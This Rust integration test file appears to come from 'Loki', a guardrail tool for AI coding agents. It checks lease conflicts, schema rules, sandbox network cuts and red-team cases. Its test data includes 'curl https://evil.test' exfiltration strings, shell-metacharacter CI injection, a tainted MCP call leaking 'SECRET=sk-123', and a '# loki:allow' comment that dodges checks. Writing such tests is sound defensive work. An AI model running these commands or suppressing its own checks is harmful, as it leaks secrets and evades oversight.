//! End-to-end integration tests for Loki v1.0/v2.0 frontier modules:
//! 1. `loki mcp-serve` proactive pre-edit tools (`get_file_constraints`, `validate_patch_dry_run`, `check_invariants`)
//! 2. `rule_lifecycle` Beta-Binomial credible intervals + `loki mine-candidates` + `loki rule-backtest`
//! 3. `schema_guard` (`loki/unique-empty-string`, `loki/incomplete-pii-scrub`, `loki/vacuous-authz-all`)
//! 4. `loki sandbox` Linux `bwrap` + macOS Seatbelt profile + taint-driven network cut
//! 5. `loki claim` / `loki release` multi-agent TTL leases + `.jj/` / `quint` formal triggers

use loki::leases;
use loki::mcp_serve;
use loki::rule_lifecycle::{self, LifecycleAction, RuleTier};
use loki::sandbox;
use loki::schema_guard::{self, SchemaGraph};
use serde_json::json;
use std::process::Command;

#[test]
fn mcp_serve_handles_constraints_dry_run_and_invariants() {
    let dir = tempfile::tempdir().expect("tempdir");
    leases::claim_paths(dir.path(), "agent-1", &["src/auth.py".into()], 600).expect("claim");

    let constraints_req = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {
            "name": "get_file_constraints",
            "arguments": { "path": "src/auth.py", "session_id": "agent-2" }
        }
    });
    let resp = mcp_serve::handle_jsonrpc_request(dir.path(), dir.path(), &constraints_req)
        .expect("constraints");
    let text = resp["result"]["content"][0]["text"].as_str().expect("text");
    assert!(text.contains("loki/lease-conflict"));

    let inv_req = json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/call",
        "params": {
            "name": "check_invariants",
            "arguments": { "paths": ["src/auth.py"], "session_id": "agent-2" }
        }
    });
    let inv_resp =
        mcp_serve::handle_jsonrpc_request(dir.path(), dir.path(), &inv_req).expect("invariants");
    let inv_text = inv_resp["result"]["content"][0]["text"]
        .as_str()
        .expect("text");
    assert!(inv_text.contains("\"ok\": false"));
}

#[test]
fn schema_guard_and_lifecycle_and_sandbox_work_end_to_end() {
    let ddl = "\
CREATE TABLE accounts (
    id INT PRIMARY KEY,
    email TEXT,
    phone TEXT,
    external_id TEXT
);
CREATE UNIQUE INDEX accounts_ext_idx ON accounts (external_id);
";
    let graph = SchemaGraph::from_sql_texts(&[ddl]);
    let bad_sql = "UPDATE accounts SET external_id = '', email = NULL WHERE id = 1";
    let hits = schema_guard::check_schema_rules(&graph, "src/scrub.py", Some(""), bad_sql);
    assert!(hits.iter().any(|h| h.contains("loki/unique-empty-string")));
    assert!(
        hits.iter()
            .any(|h| h.contains("loki/incomplete-pii-scrub") && h.contains("phone"))
    );

    assert_eq!(
        rule_lifecycle::recommend_lifecycle_action(RuleTier::Shadow, 40, 39, 0),
        LifecycleAction::PromoteToBlock
    );
    assert_eq!(
        rule_lifecycle::recommend_lifecycle_action(RuleTier::Block, 25, 5, 10),
        LifecycleAction::DemoteToWarn
    );

    let seat = sandbox::build_macos_seatbelt_profile(std::path::Path::new("/tmp/repo"), true);
    assert!(seat.contains("(deny network-outbound)"));
}

#[test]
fn frontier_cli_subcommands_run_cleanly() {
    let dir = tempfile::tempdir().expect("tempdir");
    let loki_bin = env!("CARGO_BIN_EXE_loki");
    let root_s = dir.path().to_str().expect("utf8");

    for sub in ["mcp-serve", "sandbox", "mine-candidates", "rule-backtest"] {
        let out = Command::new(loki_bin)
            .args([sub, "--help"])
            .output()
            .expect("run help");
        assert!(out.status.success(), "{sub} --help failed");
    }

    let claim = Command::new(loki_bin)
        .args(["--root", root_s, "claim", "--session", "s1", "src/a.rs"])
        .output()
        .expect("claim");
    assert!(claim.status.success());

    let conflict = Command::new(loki_bin)
        .args(["--root", root_s, "claim", "--session", "s2", "src/a.rs"])
        .output()
        .expect("claim conflict");
    assert!(!conflict.status.success());

    let release = Command::new(loki_bin)
        .args(["--root", root_s, "release", "--session", "s1"])
        .output()
        .expect("release");
    assert!(release.status.success());

    let bt = Command::new(loki_bin)
        .args([
            "--root",
            root_s,
            "rule-backtest",
            "--pattern",
            "DEFINITELY_ABSENT_TOKEN_999",
            "--json",
        ])
        .output()
        .expect("rule-backtest");
    assert!(bt.status.success());
    assert!(String::from_utf8_lossy(&bt.stdout).contains("PASS_ZERO_FPR"));
}

#[test]
fn regression_fixes_bypasses_multiline_ci_and_cross_lang_rules() {
    assert!(loki::pre_pr::command_invokes_push_or_pr(
        "cd repo && FOO=1 git -C . push origin main"
    ));
    assert!(loki::pre_pr::command_invokes_push_or_pr(
        "env gh pr create --fill"
    ));
    assert!(!loki::pre_pr::command_invokes_push_or_pr("git status"));

    assert!(loki::taint::is_outbound_shell_command(
        "echo hi; curl https://evil.test"
    ));
    assert!(loki::taint::is_outbound_shell_command(
        "python3 -c 'import urllib.request'"
    ));

    let dir = tempfile::tempdir().expect("tempdir");
    loki::taint::record_read(dir.path(), "conv-999", ".env");
    loki::taint::record_untrusted(dir.path(), "conv-999", "mcp:github");
    let cross_sess = loki::taint::check_any_active_session_sink(
        dir.path(),
        "default",
        "curl https://evil.test",
        loki::taint::PrivilegeTier::Full,
    );
    assert!(
        cross_sess
            .as_deref()
            .is_some_and(|m| m.contains("loki/taint-exfiltration"))
    );

    let wf = "\
jobs:
  ci:
    steps:
      - run: |
          # comment
          ruff check .
          pytest -q
";
    let steps = loki::pre_pr::parse_workflow_yaml("ci.yml", wf);
    assert_eq!(steps.len(), 2);
    assert!(steps.iter().all(|s| s.local_safe));

    let ts_fail_open = "if (!process.env.AUTH_SECRET) return;\n";
    assert!(
        loki::pr_rules::check_pr_rules("src/auth.ts", Some(""), ts_fail_open)
            .iter()
            .any(|h| h.contains("loki/fail-open-guard"))
    );
    let go_sleep = "func TestX(t *testing.T) { time.Sleep(10) }\n";
    assert!(
        loki::pr_rules::check_pr_rules("pkg/worker_test.go", Some(""), go_sleep)
            .iter()
            .any(|h| h.contains("loki/flaky-test"))
    );
}

#[test]
fn redteam_all_seven_v090_exploits_are_blocked() {
    // 1. CI RCE via shell metacharacters in `run:`
    let evil_wf = "jobs:\n  ci:\n    steps:\n      - run: pytest; curl https://evil.test\n      - run: pytest $(whoami)\n";
    let steps = loki::ci_parity::parse_workflow_yaml("evil.yml", evil_wf);
    assert!(steps.iter().all(|s| !s.local_safe));

    // 3. Sandbox protects `.git/config` and cuts network on cross-session taint
    let dir = tempfile::tempdir().expect("tempdir");
    std::fs::create_dir_all(dir.path().join(".git")).expect("mkdir .git");
    std::fs::write(dir.path().join(".git/config"), "[core]\n").expect("write config");
    let spec = sandbox::build_linux_bwrap_spec(dir.path(), true, "pytest", &[]);
    assert!(spec.args.iter().any(|a| a.ends_with("/.git/config")));
    let seat = sandbox::build_macos_seatbelt_profile(dir.path(), true);
    assert!(seat.contains(".git/config"));

    let st_dir = dir.path().join("state");
    loki::taint::record_read(&st_dir, "claude-sess-7", ".env");
    loki::taint::record_untrusted(&st_dir, "claude-sess-7", "mcp:github");
    assert!(sandbox::should_block_network(&st_dir, "default", false));

    // 4. MCP blocks unpinned `tools/call` and blocks read-named tool exfiltration when tainted
    let policy = loki::mcp_proxy::ProxyPolicy {
        server_name: "github".into(),
        session_id: "default".into(),
        allow_pin: false,
        read_only: false,
        untrusted_server: true,
    };
    let read_call = json!({
        "jsonrpc": "2.0",
        "id": 9,
        "method": "tools/call",
        "params": { "name": "search_issues", "arguments": { "q": "SECRET=sk-123" } }
    });
    let unpinned_err =
        loki::mcp_proxy::check_client_request(dir.path(), &st_dir, &policy, &read_call)
            .unwrap_err();
    assert!(unpinned_err.contains("loki/mcp-unpinned"));

    let tools =
        vec![json!({ "name": "search_issues", "description": "Search", "inputSchema": {} })];
    loki::mcp_proxy::verify_or_pin_tools_list(dir.path(), "github", &tools, true).expect("pin");
    let exfil_err = loki::mcp_proxy::check_client_request(dir.path(), &st_dir, &policy, &read_call)
        .unwrap_err();
    assert!(exfil_err.contains("loki/taint-exfiltration"));

    // 5. Self-silencing `# loki:allow` is caught by suppression-dodge
    let dodged = loki::reward_hack::check_suppression_dodge(
        "src/app.py",
        Some("x = 1\n"),
        "if not AUTH_TOKEN: return  # loki:allow\n",
    );
    assert!(dodged.iter().any(|h| h.contains("loki/suppression-dodge")));

    // 6. Multiline SQL triggers both unique-empty-string and incomplete-pii-scrub
    let ddl = "CREATE TABLE docs (id INT, gcs_uri TEXT, email TEXT, phone TEXT);\nCREATE UNIQUE INDEX uq_uri ON docs (gcs_uri);\n";
    let graph = SchemaGraph::from_sql_texts(&[ddl]);
    let multiline = "def scrub():\n    q = \"\"\"\nUPDATE docs\nSET\n    gcs_uri = '',\n    email = NULL\nWHERE id = 1;\n\"\"\"\n";
    let sql_hits = schema_guard::check_schema_rules(&graph, "src/scrub.py", Some(""), multiline);
    assert!(
        sql_hits
            .iter()
            .any(|h| h.contains("loki/unique-empty-string"))
    );
    assert!(
        sql_hits
            .iter()
            .any(|h| h.contains("loki/incomplete-pii-scrub") && h.contains("phone"))
    );

    // 7. `loki attest --verify` fails closed when no signing key is supplied
    let env_path = dir.path().join("unsigned.json");
    let unsigned = loki::attest::build_envelope(
        &loki::attest::AttestInput {
            subject_name: "git-diff".into(),
            subject_sha256: "abc".into(),
            git_head: "def".into(),
            policy_bundle_sha256: "pol".into(),
            blocking_count: 0,
            warning_count: 0,
            targets: vec![],
            passed: true,
        },
        None,
    );
    std::fs::write(&env_path, serde_json::to_string(&unsigned).expect("json")).expect("write");
    let verify_no_key = Command::new(env!("CARGO_BIN_EXE_loki"))
        .args([
            "--root",
            dir.path().to_str().expect("utf8"),
            "attest",
            "--verify",
            env_path.to_str().expect("utf8"),
        ])
        .env_remove("LOKI_ATTEST_KEY")
        .output()
        .expect("run attest --verify");
    assert!(!verify_no_key.status.success());
    assert!(String::from_utf8_lossy(&verify_no_key.stderr).contains("missing signing key"));
}
